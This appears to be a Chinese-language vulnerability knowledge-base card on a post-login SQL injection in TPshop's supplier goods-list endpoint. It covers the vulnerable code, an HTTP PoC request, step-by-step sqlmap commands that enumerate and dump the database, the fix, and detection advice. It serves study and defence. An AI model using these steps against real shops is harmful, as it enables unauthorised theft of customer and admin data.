---
id: web-generic-sqli-tpshop-supplier-goods-ajax-where-concat
title: TPshop 供应商后台 ajaxGoodsList 把 brand_id/is_on_sale/key_word 拼进 where 字符串：供应商登录后 SQL 注入，sqlmap 直取库表
type: scenario
domain: web
path: web/generic/sqli
technique: tpshop-supplier-goods-ajax-where-string-injection
tags:
- php
- thinkphp
- sqli
- where-clause
- code-audit
- cms
- ecommerce
- injection
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1250
  verified_at: '2026-12-14T13:00:01+08:00'
  notes: 已对照原文核对源码、PoC 与 sqlmap 截图；affected_versions 原文未标注，未设置
url: /docs/web/generic/sqli/web-generic-sqli-tpshop-supplier-goods-ajax-where-concat/
draft: false
kb_aliases:
- TPshop 后台 SQL 注入
- Supplier/goods/ajaxGoodsList 注入
- ThinkPHP where 字符串条件注入
- 供应商商品列表 where 注入
---

## 一句话结论

TPshop（基于 ThinkPHP 的开源多商家商城）供应商后台接口 `/index.php/Supplier/goods/ajaxGoodsList` 把 `I('brand_id')`、`I('is_on_sale')`、`I('key_word')` 直接拼接进字符串 `$where`，再交给 `M('Goods')->where($where)` 当作原始 SQL 条件片段执行；持有供应商登录态时，把 `brand_id` 值标成 `1*` 交给 sqlmap 即可完成注入并枚举当前库与表。

## 原理

- **入口**：`Application/supplier/Controller/Goods.php::ajaxGoodsList()` 以字符串 `$where = ' 1 = 1 '` 起头，随后逐个参数做字符串拼接：`brand_id` 拼成 `and brand_id = '".I('brand_id')."'`；`is_on_sale` 拼成 `and is_on_sale = '".I('is_on_sale')."'`；`key_word` 非空时拼成 `and (goods_name like '%$key_word%' or goods_sn like '%$key_word%')`；最后再拼上 `suppliers_id` 与 `audit = 0`。
- **sink 为什么危险**：ThinkPHP 的 `I()` 只做默认过滤，不做 SQL 转义；`where()` 接收字符串时把它作为原始条件片段拼进 SQL，不做参数绑定。参数值中的单引号可闭合字面量，`%` 与括号可改写 LIKE 表达式结构，从而注入任意条件。
- **同接口的第二处注入面**：POST 的 `orderby1`、`orderby2` 另拼成 ``$order_str = " `{$data['orderby1']}` {$data['orderby2']}"`` 进入 `->order()`，属同一函数的排序注入面（见关联卡）。
- **成立边界**：接口位于 supplier 模块，需供应商后台登录态（文章请求携带 PHPSESSID、admin_type 等 Cookie）；`brand_id` 非空、`is_on_sale !== ''`、`key_word` 非空时对应分支才会拼接。数据库为 MySQL（文章 sqlmap 指定 `--dbms "mysql"`）。

## 触发条件

- 目标为 TPshop 商城，可登录供应商后台（或已取得供应商会话）。
- 请求进入 `ajaxGoodsList`，且 `brand_id`、`is_on_sale`、`key_word` 任一非空进入拼接分支。
- 修复前版本对上述参数无 SQL 转义（文章修复改为 `I('brand_id/d')`、`I('is_on_sale/d')` 数字转换与 `addslashes(trim(...))`）。

## 利用步骤

1. 以供应商账号登录后台，进入商品列表页，抓取 `ajaxGoodsList` 请求。
2. 在 `brand_id` 值后加 `*` 作为 sqlmap 注入标记，把请求保存为 tpshop.txt。
3. `sqlmap -r tpshop.txt --random-agent --batch --dbms "mysql"` 确认注入点（文章识别出布尔/时间盲注与报错）。
4. `sqlmap -r tpshop.txt --random-agent --batch --dbms "mysql" --current-db` 取当前库（文章环境为 tpshop3.0）。
5. `sqlmap -r tpshop.txt --random-agent --batch --dbms "mysql" -D tpshop3.0 --tables` 枚举表，继续 dump 管理员/订单等表。

## PoC

```
POST /index.php/Supplier/goods/ajaxGoodsList/brand_id/1*/is_on_sale/1/key_word/1 HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<supplier session>; admin_type=1

orderby1=brand_id&orderby2=asc
```

`brand_id=1*` 中的 `*` 为 sqlmap 注入标记；`key_word=1'` 也可在 LIKE 处触发 SQL 报错，用于手工确认注入。

## 变体与关联

- 同一函数 POST 的 `orderby1`/`orderby2` 直接拼进 ORDER BY，构成同接口的排序注入面（另见排序注入场景卡）。
- `is_on_sale` 语义上是数字，但代码用引号包裹拼接，同样可用单引号闭合注入。
- 修复方式：`brand_id`/`is_on_sale` 用 `I('.../d')` 强制转数字，`key_word` 用 `addslashes(trim(...))`；彻底修复应改为数组条件/参数绑定，并对 LIKE 通配符转义。

## 检测与防御

- 检测：审计 ThinkPHP 项目中的字符串 where 拼接（`where("... '".I('x')."'")`）；WAF 与访问日志关注 brand_id、key_word 中的单引号、`%27`、`and/or` 组合与 sqlmap 特征 UA。
- 防御：where 条件改为数组形式（`['brand_id' => $id]`）或参数绑定；数字参数强制 intval；key_word 做白名单校验并转义 LIKE 通配符；后台权限校验只能提高门槛，不能替代 SQL 修复。
